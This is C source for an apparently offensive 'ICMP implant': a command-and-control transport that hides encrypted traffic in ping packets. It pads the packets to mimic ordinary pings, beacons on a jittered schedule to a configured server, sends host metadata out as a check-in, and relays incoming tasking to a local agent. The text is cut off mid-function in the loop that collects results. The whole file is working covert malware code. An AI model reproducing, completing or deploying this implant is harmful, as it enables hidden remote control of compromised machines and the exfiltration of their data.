#include "icmp_implant.h"
#include "monocypher.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/time.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <poll.h>

/* ── TLV helpers ─────────────────────────────────────────────── */

int tlv_iter_next(const uint8_t **buf, size_t *remaining, tlv_entry_t *out)
{
    if (*remaining < 5) return -1;
    uint8_t raw_type = (*buf)[0];
    out->is_parent = (raw_type & TLV_PARENT_FLAG) != 0;
    out->type = raw_type & 0x7F;
    memcpy(&out->length, *buf + 1, 4);
    if (5 + out->length > *remaining) return -1;
    out->data = (uint8_t *)(*buf + 5);
    *buf += 5 + out->length;
    *remaining -= 5 + out->length;
    return 0;
}

typedef struct {
    uint8_t *buf;
    size_t   len;
    size_t   cap;
} builder_t;

static void builder_init(builder_t *b, size_t cap)
{
    b->buf = malloc(cap);
    b->len = 0;
    b->cap = cap;
}

static void builder_ensure(builder_t *b, size_t need)
{
    while (b->len + need > b->cap) {
        b->cap *= 2;
        b->buf = realloc(b->buf, b->cap);
    }
}

static void builder_add_raw(builder_t *b, uint8_t type, const uint8_t *data, uint32_t len)
{
    builder_ensure(b, 5 + len);
    b->buf[b->len++] = type;
    memcpy(b->buf + b->len, &len, 4);
    b->len += 4;
    if (data && len > 0) {
        memcpy(b->buf + b->len, data, len);
        b->len += len;
    }
}

static void builder_add_uint32(builder_t *b, uint8_t type, uint32_t val)
{
    builder_add_raw(b, type, (const uint8_t *)&val, 4);
}

static void builder_add_byte(builder_t *b, uint8_t type, uint8_t val)
{
    builder_add_raw(b, type, &val, 1);
}

static uint8_t *builder_finish_parent(builder_t *inner, uint8_t type, size_t *out_len)
{
    size_t total = 5 + inner->len;
    uint8_t *result = malloc(total);
    result[0] = type | TLV_PARENT_FLAG;
    uint32_t clen = (uint32_t)inner->len;
    memcpy(result + 1, &clen, 4);
    memcpy(result + 5, inner->buf, inner->len);
    *out_len = total;
    return result;
}

/* ── IPC (Unix domain socket) ────────────────────────────────── */

static int ipc_connect(const char *sock_path)
{
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    struct sockaddr_un addr;
    memset(&addr, 0, sizeof(addr));
    addr.sun_family = AF_UNIX;
    strncpy(addr.sun_path, sock_path, sizeof(addr.sun_path) - 1);

    int retries = 20;
    while (retries-- > 0) {
        if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) == 0)
            return fd;
        usleep(100000);
    }

    close(fd);
    return -1;
}

static int ipc_send_frame(int fd, const uint8_t *data, uint32_t len)
{
    uint8_t hdr[4];
    memcpy(hdr, &len, 4);
    size_t sent = 0;
    while (sent < 4) {
        ssize_t n = send(fd, hdr + sent, 4 - sent, 0);
        if (n <= 0) return -1;
        sent += n;
    }
    if (len > 0 && data) {
        sent = 0;
        while (sent < len) {
            ssize_t n = send(fd, data + sent, len - sent, 0);
            if (n <= 0) return -1;
            sent += n;
        }
    }
    return 0;
}

static int ipc_recv_frame(int fd, uint8_t **out_data, uint32_t *out_len)
{
    uint8_t hdr[4];
    size_t got = 0;
    while (got < 4) {
        ssize_t n = recv(fd, hdr + got, 4 - got, 0);
        if (n <= 0) return -1;
        got += n;
    }
    uint32_t len;
    memcpy(&len, hdr, 4);
    if (len == 0) {
        *out_data = NULL;
        *out_len = 0;
        return 0;
    }
    if (len > 10 * 1024 * 1024) return -1;
    uint8_t *buf = malloc(len);
    if (!buf) return -1;
    got = 0;
    while (got < len) {
        ssize_t n = recv(fd, buf + got, len - got, 0);
        if (n <= 0) { free(buf); return -1; }
        got += n;
    }
    *out_data = buf;
    *out_len = len;
    return 0;
}

/* ── IPC message builders ────────────────────────────────────── */

static uint8_t *build_ipc_msg(uint8_t msg_type, uint32_t seq,
                               const uint8_t *data, size_t data_len,
                               size_t *out_len)
{
    builder_t inner;
    builder_init(&inner, 64 + data_len);
    builder_add_uint32(&inner, IPC_CHILD_SEQNR, seq);
    if (data && data_len > 0)
        builder_add_raw(&inner, IPC_CHILD_DATA, data, (uint32_t)data_len);
    uint8_t *result = builder_finish_parent(&inner, msg_type, out_len);
    free(inner.buf);
    return result;
}

static uint8_t *build_config_ack(uint32_t seq_id, size_t *out_len)
{
    builder_t inner;
    builder_init(&inner, 32);
    builder_add_byte(&inner, IPC_CHILD_COMMAND, 0x00);
    builder_add_uint32(&inner, IPC_CHILD_SEQNR, seq_id);
    builder_add_byte(&inner, IPC_CHILD_IS_SUCCESS, 0x01);
    uint8_t *result = builder_finish_parent(&inner, IPC_MSG_CALLBACK, out_len);
    free(inner.buf);
    return result;
}

/* ── Random bytes ────────────────────────────────────────────── */

static void random_bytes(uint8_t *buf, uint32_t len)
{
    arc4random_buf(buf, len);
}

/* ── ICMP config parser ──────────────────────────────────────── */

static int parse_icmp_config(const uint8_t *data, uint32_t data_len, icmp_config_t *cfg)
{
    memset(cfg, 0, sizeof(*cfg));
    cfg->beacon_min_ms = 2000;
    cfg->beacon_max_ms = 5000;

    static const uint8_t cfg_marker[] = "ICMPCFG";
    uint32_t offset = 0;

    for (uint32_t i = 0; i + 8 <= data_len; i++) {
        if (memcmp(data + i, cfg_marker, 7) == 0 && data[i + 7] == '\0') {
            offset = i + 8;
            break;
        }
    }

    if (offset == 0 && data_len > 5 && data[0] == (0x01 | TLV_PARENT_FLAG))
        offset = 0;

    if (offset < data_len && data[offset] == (0x01 | TLV_PARENT_FLAG)) {
        uint32_t root_len;
        memcpy(&root_len, data + offset + 1, 4);
        offset += 5;
        data_len = offset + root_len;
    }

    while (offset + 5 <= data_len) {
        uint8_t type = data[offset];
        uint32_t len;
        memcpy(&len, data + offset + 1, 4);
        offset += 5;
        if (offset + len > data_len) break;

        switch (type) {
            case CFG_TLV_SERVER_IP: {
                uint32_t copy = len < sizeof(cfg->server_ip) - 1 ? len : sizeof(cfg->server_ip) - 1;
                memcpy(cfg->server_ip, data + offset, copy);
                cfg->server_ip[copy] = '\0';
                break;
            }
            case CFG_TLV_SERVER_PUBKEY:
                if (len >= X25519_KEY_SIZE)
                    memcpy(cfg->server_pubkey, data + offset, X25519_KEY_SIZE);
                break;
            case CFG_TLV_BEACON_MIN:
                if (len >= 4) memcpy(&cfg->beacon_min_ms, data + offset, 4);
                break;
            case CFG_TLV_BEACON_MAX:
                if (len >= 4) memcpy(&cfg->beacon_max_ms, data + offset, 4);
                break;
            case CFG_TLV_SESSION_ID:
                if (len >= SESSION_ID_SIZE)
                    memcpy(cfg->session_id, data + offset, SESSION_ID_SIZE);
                break;
            case CFG_TLV_PROTO_SEED:
                if (len >= PROTO_SEED_SIZE)
                    memcpy(cfg->protocol_seed, data + offset, PROTO_SEED_SIZE);
                break;
        }
        offset += len;
    }

    return (cfg->server_ip[0] != '\0') ? 0 : -1;
}

/* ── ICMP transport (macOS SOCK_DGRAM + IPPROTO_ICMP) ────────── */

static uint16_t icmp_checksum(const void *data, size_t len)
{
    const uint16_t *p = (const uint16_t *)data;
    uint32_t sum = 0;
    while (len > 1) {
        sum += *p++;
        len -= 2;
    }
    if (len == 1)
        sum += *(const uint8_t *)p;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (uint16_t)~sum;
}

static int icmp_init(icmp_transport_t *ctx, const char *server_ip)
{
    memset(ctx, 0, sizeof(*ctx));
    ctx->sock_fd = -1;

    ctx->dest_addr = inet_addr(server_ip);
    if (ctx->dest_addr == INADDR_NONE)
        return -1;

    ctx->sock_fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_ICMP);
    if (ctx->sock_fd < 0)
        return -1;

    ctx->icmp_id = (uint16_t)(getpid() & 0xFFFF);
    ctx->icmp_seq = 0;
    return 0;
}

static void icmp_close(icmp_transport_t *ctx)
{
    if (ctx->sock_fd >= 0) {
        close(ctx->sock_fd);
        ctx->sock_fd = -1;
    }
}

static int icmp_exchange(icmp_transport_t *ctx,
                         const uint8_t *send_data, uint16_t send_len,
                         uint8_t *reply_data, uint16_t *reply_len,
                         uint32_t timeout_ms)
{
    uint16_t pkt_len = sizeof(icmp_hdr_t) + send_len;
    uint8_t pkt_buf[1500];
    if (pkt_len > sizeof(pkt_buf))
        return -1;

    icmp_hdr_t *hdr = (icmp_hdr_t *)pkt_buf;
    hdr->type = ICMP_ECHO_REQUEST;
    hdr->code = 0;
    hdr->checksum = 0;
    hdr->id = htons(ctx->icmp_id);
    hdr->seq = htons(ctx->icmp_seq);

    if (send_len > 0)
        memcpy(pkt_buf + sizeof(icmp_hdr_t), send_data, send_len);

    hdr->checksum = icmp_checksum(pkt_buf, pkt_len);
    ctx->icmp_seq++;

    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = ctx->dest_addr;

    ssize_t sent = sendto(ctx->sock_fd, pkt_buf, pkt_len, 0,
                          (struct sockaddr *)&dest, sizeof(dest));
    if (sent < 0)
        return -1;

    uint16_t expected_seq = hdr->seq;
    uint32_t elapsed = 0;

    while (elapsed < timeout_ms) {
        struct pollfd pfd;
        pfd.fd = ctx->sock_fd;
        pfd.events = POLLIN;
        pfd.revents = 0;

        int remaining = (int)(timeout_ms - elapsed);
        if (remaining <= 0) break;

        struct timeval before, after;
        gettimeofday(&before, NULL);

        int poll_ret = poll(&pfd, 1, remaining);
        if (poll_ret < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        if (poll_ret == 0) break;

        gettimeofday(&after, NULL);
        elapsed += (uint32_t)((after.tv_sec - before.tv_sec) * 1000 +
                              (after.tv_usec - before.tv_usec) / 1000);

        ssize_t n = recvfrom(ctx->sock_fd, ctx->recv_buf, sizeof(ctx->recv_buf),
                             0, NULL, NULL);
        if (n <= 0) continue;

        /* Skip IP header if present (macOS SOCK_DGRAM may include it) */
        int ip_hdr_len = 0;
        if (n >= 1 && (ctx->recv_buf[0] >> 4) == 4) {
            ip_hdr_len = (ctx->recv_buf[0] & 0x0F) * 4;
        }

        if (n < ip_hdr_len + (ssize_t)sizeof(icmp_hdr_t))
            continue;

        icmp_hdr_t *reply_hdr = (icmp_hdr_t *)(ctx->recv_buf + ip_hdr_len);
        if (reply_hdr->type != ICMP_ECHO_REPLY) continue;
        /* SOCK_DGRAM: kernel assigns its own ICMP ID — skip ID check */
        if (reply_hdr->seq != expected_seq) continue;

        int data_len = (int)n - ip_hdr_len - (int)sizeof(icmp_hdr_t);
        if (data_len < 0) data_len = 0;
        if (data_len > ICMP_MAX_DATA_SIZE) data_len = ICMP_MAX_DATA_SIZE;

        /* SOCK_DGRAM: kernel auto-replies echo our sent data back.
         * Discard replies whose payload matches what we sent — those
         * are kernel echo-backs, not C2 responses. */
        if (data_len == (int)send_len && send_len > 0) {
            const uint8_t *reply_payload = ctx->recv_buf + ip_hdr_len + sizeof(icmp_hdr_t);
            int same = 1;
            for (int i = 0; i < data_len; i++) {
                if (reply_payload[i] != send_data[i]) { same = 0; break; }
            }
            if (same) continue; /* Skip kernel echo-back */
        }

        if (data_len > 0)
            memcpy(reply_data, ctx->recv_buf + ip_hdr_len + sizeof(icmp_hdr_t), data_len);
        *reply_len = (uint16_t)data_len;
        return 0;
    }

    return -1;
}

/* ── Crypto protocol ─────────────────────────────────────────── */

static void derive_keys(session_t *session, const icmp_config_t *config)
{
    /* ts_mask = blake2b-256("icmp-ts-v1" || seed)[0:8] */
    {
        const char domain[] = "icmp-ts-v1";
        uint8_t msg[10 + PROTO_SEED_SIZE];
        memcpy(msg, domain, 10);
        memcpy(msg + 10, config->protocol_seed, PROTO_SEED_SIZE);
        uint8_t hash[32];
        crypto_blake2b(hash, 32, msg, sizeof(msg));
        memcpy(session->ts_mask, hash, 8);
    }

    /* daily_key = blake2b("icmp-epoch-v1" || seed || epoch_day_le32) */
    uint8_t daily_key[32];
    {
        struct timeval tv;
        gettimeofday(&tv, NULL);
        uint32_t epoch_day = (uint32_t)(tv.tv_sec / 86400);

        const char domain[] = "icmp-epoch-v1";
        uint8_t msg[13 + PROTO_SEED_SIZE + 4];
        memcpy(msg, domain, 13);
        memcpy(msg + 13, config->protocol_seed, PROTO_SEED_SIZE);
        memcpy(msg + 13 + PROTO_SEED_SIZE, &epoch_day, 4);
        uint8_t hash[32];
        crypto_blake2b(hash, 32, msg, sizeof(msg));
        memcpy(daily_key, hash, 32);
    }

    /* init_key = blake2b("icmp-init-v1" || server_pubkey || seed || daily_key) */
    {
        const char domain[] = "icmp-init-v1";
        uint8_t msg[12 + X25519_KEY_SIZE + PROTO_SEED_SIZE + 32];
        memcpy(msg, domain, 12);
        memcpy(msg + 12, config->server_pubkey, X25519_KEY_SIZE);
        memcpy(msg + 12 + X25519_KEY_SIZE, config->protocol_seed, PROTO_SEED_SIZE);
        memcpy(msg + 12 + X25519_KEY_SIZE + PROTO_SEED_SIZE, daily_key, 32);
        uint8_t hash[32];
        crypto_blake2b(hash, 32, msg, sizeof(msg));
        memcpy(session->init_key, hash, 32);
    }

    crypto_wipe(daily_key, 32);
}

static void build_masked_timestamp(uint8_t *out_ts, const uint8_t *ts_mask)
{
    struct timeval tv;
    gettimeofday(&tv, NULL);
    uint32_t sec = (uint32_t)tv.tv_sec;
    uint32_t usec = (uint32_t)tv.tv_usec;
    memcpy(out_ts, &sec, 4);
    memcpy(out_ts + 4, &usec, 4);
    for (int i = 0; i < 8; i++)
        out_ts[i] ^= ts_mask[i];
}

static int proto_encode(session_t *session, uint8_t msg_type, uint8_t flags,
                        const uint8_t *payload, uint16_t payload_len,
                        uint8_t *out_buf, uint16_t *out_len)
{
    uint8_t timestamp[PROTO_TIMESTAMP_SIZE];
    build_masked_timestamp(timestamp, session->ts_mask);

    uint16_t inner_len = PROTO_INNER_HEADER_SIZE + payload_len;
    uint8_t inner[ICMP_MAX_DATA_SIZE];
    memcpy(inner, &session->tx_counter, 4);
    inner[4] = msg_type;
    inner[5] = flags;
    uint16_t frag_id = 0;
    memcpy(inner + 6, &frag_id, 2);
    if (payload && payload_len > 0)
        memcpy(inner + PROTO_INNER_HEADER_SIZE, payload, payload_len);

    uint8_t nonce[PROTO_NONCE_SIZE];
    random_bytes(nonce, PROTO_NONCE_SIZE);

    const uint8_t *key;
    if (msg_type == MSG_INIT_REQ || msg_type == MSG_INIT_RSP)
        key = session->init_key;
    else
        key = session->shared_secret;

    uint8_t ciphertext[ICMP_MAX_DATA_SIZE];
    uint8_t mac[PROTO_MAC_SIZE];
    crypto_aead_lock(ciphertext, mac, key, nonce,
                     timestamp, PROTO_TIMESTAMP_SIZE,
                     inner, inner_len);

    uint16_t offset = 0;
    memcpy(out_buf + offset, timestamp, PROTO_TIMESTAMP_SIZE);
    offset += PROTO_TIMESTAMP_SIZE;
    memcpy(out_buf + offset, nonce, PROTO_NONCE_SIZE);
    offset += PROTO_NONCE_SIZE;
    memcpy(out_buf + offset, ciphertext, inner_len);
    offset += inner_len;
    memcpy(out_buf + offset, mac, PROTO_MAC_SIZE);
    offset += PROTO_MAC_SIZE;

    uint16_t target = 56;
    if (msg_type == MSG_HEARTBEAT || msg_type == MSG_POLL || msg_type == MSG_ACK) {
        uint8_t jitter_byte;
        random_bytes(&jitter_byte, 1);
        int16_t jitter = (int16_t)(jitter_byte % 13) - 6;
        target = (uint16_t)(56 + jitter);
        if (target < offset) target = offset;
        if (target > ICMP_MAX_DATA_SIZE) target = ICMP_MAX_DATA_SIZE;
    } else {
        if (offset < 56) target = 56;
        else target = offset;
        uint8_t extra;
        random_bytes(&extra, 1);
        target += (extra % 16);
        if (target > ICMP_MAX_DATA_SIZE) target = ICMP_MAX_DATA_SIZE;
    }

    if (target > offset) {
        for (uint16_t p = 0; offset < target; p++, offset++)
            out_buf[offset] = 'a' + (p % 23);
    }

    *out_len = offset;
    session->tx_counter++;
    return 0;
}

static int proto_decode(session_t *session, const uint8_t *data, uint16_t data_len,
                        decoded_pkt_t *pkt)
{
    if (data_len < PROTO_OVERHEAD + PROTO_INNER_HEADER_SIZE)
        return -1;

    const uint8_t *masked_ts = data;
    const uint8_t *nonce = data + PROTO_TIMESTAMP_SIZE;
    const uint8_t *blob = data + PROTO_TIMESTAMP_SIZE + PROTO_NONCE_SIZE;
    uint16_t blob_len = data_len - PROTO_TIMESTAMP_SIZE - PROTO_NONCE_SIZE;

    uint16_t min_ct_mac = PROTO_MAC_SIZE + PROTO_INNER_HEADER_SIZE;
    int max_strip = (int)blob_len - (int)min_ct_mac;
    if (max_strip < 0) return -1;
    if (max_strip > 256) max_strip = 256;

    const uint8_t *keys[2] = { session->shared_secret, session->init_key };
    int num_keys = (session->state >= 2) ? 2 : 1;
    if (session->state < 2) {
        keys[0] = session->init_key;
        num_keys = 1;
    }

    for (int k = 0; k < num_keys; k++) {
        for (int strip = 0; strip <= max_strip; strip++) {
            uint16_t try_len = blob_len - (uint16_t)strip;
            if (try_len < min_ct_mac) break;

            uint16_t ct_len = try_len - PROTO_MAC_SIZE;
            const uint8_t *ct = blob;
            const uint8_t *mac = blob + ct_len;

            uint8_t plaintext[ICMP_MAX_DATA_SIZE];
            if (crypto_aead_unlock(plaintext, mac, keys[k], nonce,
                                   masked_ts, PROTO_TIMESTAMP_SIZE,
                                   ct, ct_len) == 0) {
                if (ct_len < PROTO_INNER_HEADER_SIZE) continue;

                memcpy(&pkt->seq_num, plaintext, 4);
                pkt->msg_type = plaintext[4];
                pkt->flags = plaintext[5];
                memcpy(&pkt->frag_id, plaintext + 6, 2);

                pkt->payload_len = ct_len - PROTO_INNER_HEADER_SIZE;
                if (pkt->payload_len > 0 && pkt->payload_len <= MAX_PAYLOAD_PER_PACKET)
                    memcpy(pkt->payload, plaintext + PROTO_INNER_HEADER_SIZE,
                           pkt->payload_len);

                session->rx_counter++;
                return 0;
            }
        }
    }
    return -1;
}

static int key_exchange(session_t *session, icmp_transport_t *icmp)
{
    random_bytes(session->local_private_key, X25519_KEY_SIZE);
    crypto_x25519_public_key(session->local_public_key, session->local_private_key);

    uint8_t pkt_buf[ICMP_MAX_DATA_SIZE];
    uint16_t pkt_len = 0;
    if (proto_encode(session, MSG_INIT_REQ, FLAG_SINGLE,
                     session->local_public_key, X25519_KEY_SIZE,
                     pkt_buf, &pkt_len) != 0)
        return -1;

    uint8_t reply_buf[ICMP_MAX_DATA_SIZE];
    uint16_t reply_len = 0;
    if (icmp_exchange(icmp, pkt_buf, pkt_len, reply_buf, &reply_len, 10000) != 0)
        return -1;

    decoded_pkt_t reply;
    for (int tries = 0; tries < 3; tries++) {
        int dec_rc = proto_decode(session, reply_buf, reply_len, &reply);
        if (dec_rc == 0
            && reply.msg_type == MSG_INIT_RSP
            && reply.payload_len == X25519_KEY_SIZE)
            break;
        if (tries < 2) {
            if (icmp_exchange(icmp, pkt_buf, pkt_len, reply_buf, &reply_len, 10000) != 0)
                return -1;
        } else {
            return -1;
        }
    }

    memcpy(session->remote_public_key, reply.payload, X25519_KEY_SIZE);
    uint8_t raw_secret[X25519_KEY_SIZE];
    crypto_x25519(raw_secret, session->local_private_key, session->remote_public_key);

    int zero = 1;
    for (int i = 0; i < X25519_KEY_SIZE; i++) {
        if (raw_secret[i] != 0) { zero = 0; break; }
    }
    if (zero) return -1;

    {
        const char domain[] = "icmp-c2-key-v1";
        uint8_t msg[14 + X25519_KEY_SIZE];
        memcpy(msg, domain, 14);
        memcpy(msg + 14, raw_secret, X25519_KEY_SIZE);
        crypto_blake2b(session->shared_secret, 32, msg, sizeof(msg));
    }
    crypto_wipe(raw_secret, X25519_KEY_SIZE);

    session->state = 2;
    return 0;
}

/* ── Send fragmented data over ICMP ──────────────────────────── */

static int send_fragmented(session_t *session, icmp_transport_t *icmp,
                           uint8_t msg_type, const uint8_t *data, uint32_t data_len)
{
    uint8_t pkt_buf[ICMP_MAX_DATA_SIZE];
    uint8_t reply_buf[ICMP_MAX_DATA_SIZE];
    uint16_t pkt_len = 0, reply_len = 0;

    if (data_len <= MAX_PAYLOAD_PER_PACKET) {
        if (proto_encode(session, msg_type, FLAG_SINGLE,
                         data, (uint16_t)data_len, pkt_buf, &pkt_len) != 0)
            return -1;
        return icmp_exchange(icmp, pkt_buf, pkt_len, reply_buf, &reply_len, 5000);
    }

    uint32_t offset = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint16_t chunk = (remaining > MAX_PAYLOAD_PER_PACKET)
                       ? (uint16_t)MAX_PAYLOAD_PER_PACKET : (uint16_t)remaining;

        uint8_t flags = 0;
        if (offset == 0) flags |= FLAG_FIRST_FRAG;
        if (offset + chunk >= data_len) flags |= FLAG_LAST_FRAG;
        else flags |= FLAG_MORE_FRAGS;

        if (proto_encode(session, msg_type, flags,
                         data + offset, chunk, pkt_buf, &pkt_len) != 0)
            return -1;

        if (icmp_exchange(icmp, pkt_buf, pkt_len, reply_buf, &reply_len, 5000) != 0)
            return -1;

        uint8_t jitter;
        random_bytes(&jitter, 1);
        usleep((30 + (jitter % 170)) * 1000);

        offset += chunk;
    }
    return 0;
}

/* ── Jittered sleep ──────────────────────────────────────────── */

static uint32_t jittered_sleep_ms(const icmp_config_t *cfg)
{
    uint32_t range = cfg->beacon_max_ms - cfg->beacon_min_ms;
    if (range == 0) return cfg->beacon_min_ms;
    uint32_t rand_val;
    random_bytes((uint8_t *)&rand_val, 4);
    uint32_t base = cfg->beacon_min_ms + (rand_val % range);
    if ((rand_val & 0xFF) < 13) {
        uint32_t extra;
        random_bytes((uint8_t *)&extra, 4);
        base = cfg->beacon_max_ms + (extra % (cfg->beacon_max_ms * 2));
    }
    return base;
}

/* ── ENTRY POINT ─────────────────────────────────────────────── */

__attribute__((visibility("default")))
void start(const char *pipe_path)
{
    int ipc_fd = ipc_connect(pipe_path);
    if (ipc_fd < 0) return;

    /* Read initial config frame from agent */
    uint8_t *init_frame = NULL;
    uint32_t init_len = 0;
    if (ipc_recv_frame(ipc_fd, &init_frame, &init_len) != 0) {
        close(ipc_fd);
        return;
    }

    /* Extract config data from IPC wrapper TLV */
    uint8_t *cfg_data = init_frame;
    size_t cfg_data_len = init_len;
    uint32_t config_seq_id = 0;

    if (init_len >= 5) {
        tlv_entry_t wrapper;
        const uint8_t *wp = init_frame;
        size_t wr = init_len;
        if (tlv_iter_next(&wp, &wr, &wrapper) == 0 && wrapper.is_parent) {
            const uint8_t *cp = wrapper.data;
            size_t cr = wrapper.length;
            tlv_entry_t ce;
            while (tlv_iter_next(&cp, &cr, &ce) == 0) {
                if (ce.type == (IPC_CHILD_SEQNR & 0x7F) && ce.length >= 4)
                    memcpy(&config_seq_id, ce.data, 4);
                if (ce.type == (IPC_CHILD_DATA & 0x7F)) {
                    cfg_data = ce.data;
                    cfg_data_len = ce.length;
                }
            }
        }
    }

    icmp_config_t config;
    if (parse_icmp_config(cfg_data, (uint32_t)cfg_data_len, &config) != 0) {
        free(init_frame);
        close(ipc_fd);
        return;
    }
    free(init_frame);

    /* Send config ACK */
    {
        size_t ack_len;
        uint8_t *ack = build_config_ack(config_seq_id, &ack_len);
        if (ack) {
            ipc_send_frame(ipc_fd, ack, (uint32_t)ack_len);
            free(ack);
        }
    }

    /* Keepalive poll */
    {
        uint32_t seq = 1;
        size_t rr_len;
        uint8_t *rr = build_ipc_msg(IPC_MSG_RESULT_REQ, seq++, NULL, 0, &rr_len);
        ipc_send_frame(ipc_fd, rr, (uint32_t)rr_len);
        free(rr);
        uint8_t *resp = NULL;
        uint32_t resp_len = 0;
        ipc_recv_frame(ipc_fd, &resp, &resp_len);
        free(resp);
    }

    /* Request metadata from agent */
    uint32_t ipc_seq = 2;
    uint8_t *metadata_buf = NULL;
    size_t metadata_len = 0;
    {
        size_t meta_req_len;
        uint8_t *meta_req = build_ipc_msg(IPC_MSG_METADATA_REQ, ipc_seq++, NULL, 0, &meta_req_len);
        ipc_send_frame(ipc_fd, meta_req, (uint32_t)meta_req_len);
        free(meta_req);

        uint8_t *meta_resp = NULL;
        uint32_t meta_resp_len = 0;
        if (ipc_recv_frame(ipc_fd, &meta_resp, &meta_resp_len) == 0 &&
            meta_resp && meta_resp_len >= 5) {
            tlv_entry_t msg;
            const uint8_t *mp = meta_resp;
            size_t mr = meta_resp_len;
            if (tlv_iter_next(&mp, &mr, &msg) == 0 && msg.is_parent) {
                const uint8_t *cp = msg.data;
                size_t cr = msg.length;
                tlv_entry_t ce;
                while (tlv_iter_next(&cp, &cr, &ce) == 0) {
                    if (ce.type == (IPC_CHILD_DATA & 0x7F)) {
                        metadata_buf = malloc(ce.length);
                        memcpy(metadata_buf, ce.data, ce.length);
                        metadata_len = ce.length;
                        break;
                    }
                }
            }
        }
        free(meta_resp);
    }

    /* Keepalive after metadata */
    {
        size_t rr_len;
        uint8_t *rr = build_ipc_msg(IPC_MSG_RESULT_REQ, ipc_seq++, NULL, 0, &rr_len);
        ipc_send_frame(ipc_fd, rr, (uint32_t)rr_len);
        free(rr);
        uint8_t *resp = NULL;
        uint32_t resp_len = 0;
        ipc_recv_frame(ipc_fd, &resp, &resp_len);
        free(resp);
    }

    /* Init ICMP transport */
    icmp_transport_t icmp;
    if (icmp_init(&icmp, config.server_ip) != 0) {
        free(metadata_buf);
        close(ipc_fd);
        return;
    }

    /* Derive protocol keys */
    session_t session;
    memset(&session, 0, sizeof(session));
    derive_keys(&session, &config);

    /* Key exchange */
    for (int attempt = 0; attempt < 5; attempt++) {
        if (key_exchange(&session, &icmp) == 0)
            goto kex_ok;
        usleep(jittered_sleep_ms(&config) * 1000);
    }
    icmp_close(&icmp);
    free(metadata_buf);
    close(ipc_fd);
    return;
kex_ok:

    /* Keepalive after key exchange */
    {
        size_t rr_len;
        uint8_t *rr = build_ipc_msg(IPC_MSG_RESULT_REQ, ipc_seq++, NULL, 0, &rr_len);
        ipc_send_frame(ipc_fd, rr, (uint32_t)rr_len);
        free(rr);
        uint8_t *resp = NULL;
        uint32_t resp_len = 0;
        ipc_recv_frame(ipc_fd, &resp, &resp_len);
        free(resp);
    }

    /* Send metadata to server as CHECKIN */
    if (metadata_buf && metadata_len > 0) {
        send_fragmented(&session, &icmp, MSG_CHECKIN, metadata_buf, (uint32_t)metadata_len);
        free(metadata_buf);
        metadata_buf = NULL;
    }

    /* ── Main beacon loop ────────────────────────────────────── */
    int frag_continuation = 0;
    uint8_t *reasm_buf = NULL;
    uint32_t reasm_len = 0;
    uint32_t reasm_cap = 0;

    while (1) {
        if (!frag_continuation) {
            uint16_t pre_jitter;
            random_bytes((uint8_t *)&pre_jitter, 2);
            usleep((pre_jitter % 500) * 1000);
        }

        /* Poll C2 server */
        uint8_t poll_buf[ICMP_MAX_DATA_SIZE];
        uint16_t poll_len = 0;
        if (proto_encode(&session, MSG_POLL, FLAG_SINGLE, NULL, 0,
                         poll_buf, &poll_len) != 0) {
            frag_continuation = 0;
            usleep(jittered_sleep_ms(&config) * 1000);
            continue;
        }

        uint8_t reply_buf[ICMP_MAX_DATA_SIZE];
        uint16_t reply_len = 0;
        uint32_t recv_timeout = config.beacon_max_ms > 5000 ? config.beacon_max_ms : 5000;

        if (icmp_exchange(&icmp, poll_buf, poll_len, reply_buf, &reply_len, recv_timeout) != 0) {
            frag_continuation = 0;
            usleep(jittered_sleep_ms(&config) * 1000);
            continue;
        }

        /* Decode server response */
        decoded_pkt_t server_pkt;
        int decode_ret = -1;
        if (reply_len > 0)
            decode_ret = proto_decode(&session, reply_buf, reply_len, &server_pkt);

        /* Handle CONFIG_UPDATE */
        if (decode_ret == 0 && server_pkt.msg_type == MSG_CONFIG_UPDATE
            && server_pkt.payload_len >= 8) {
            uint32_t new_min, new_max;
            memcpy(&new_min, server_pkt.payload, 4);
            memcpy(&new_max, server_pkt.payload + 4, 4);
            if (new_min >= 1000 && new_max >= new_min) {
                config.beacon_min_ms = new_min;
                config.beacon_max_ms = new_max;
            }
        }

        /* Handle TASKING with fragment reassembly */
        int task_delivered = 0;
        frag_continuation = 0;

        if (decode_ret == 0 && server_pkt.msg_type == MSG_TASKING && server_pkt.payload_len > 0) {

            if (server_pkt.flags == FLAG_SINGLE) {
                size_t sd_len;
                uint8_t *sd = build_ipc_msg(IPC_MSG_SERVER_DATA, ipc_seq++,
                                            server_pkt.payload, server_pkt.payload_len, &sd_len);
                ipc_send_frame(ipc_fd, sd, (uint32_t)sd_len);
                free(sd);
                task_delivered = 1;

            } else {
                if (server_pkt.flags & FLAG_FIRST_FRAG) {
                    free(reasm_buf);
                    reasm_cap = 64 * 1024;
                    reasm_buf = malloc(reasm_cap);
                    reasm_len = 0;
                }

                if (reasm_buf && server_pkt.payload_len > 0) {
                    while (reasm_len + server_pkt.payload_len > reasm_cap) {
                        reasm_cap *= 2;
                        reasm_buf = realloc(reasm_buf, reasm_cap);
                    }
                    memcpy(reasm_buf + reasm_len, server_pkt.payload, server_pkt.payload_len);
                    reasm_len += server_pkt.payload_len;
                }

                if (server_pkt.flags & FLAG_LAST_FRAG) {
                    if (reasm_buf && reasm_len > 0) {
                        size_t sd_len;
                        uint8_t *sd = build_ipc_msg(IPC_MSG_SERVER_DATA, ipc_seq++,
                                                    reasm_buf, reasm_len, &sd_len);
                        ipc_send_frame(ipc_fd, sd, (uint32_t)sd_len);
                        free(sd);
                        task_delivered = 1;
                    }
                    free(reasm_buf);
                    reasm_buf = NULL;
                    reasm_len = 0;
                    reasm_cap = 0;
                } else {
                    frag_continuation = 1;
                    continue;
                }
            }
        }

        /* Poll agent for results */
        {
            int max_polls = task_delivered ? 15 : 5;
            int poll_delay_ms = task_delivered ? 200 : 100;
            int consecutive_empty = 0;

            if (task_delivered)
                usleep(500 * 1000);

            for (int rp = 0; rp < max_polls; rp++) {
                size_t rr_len;
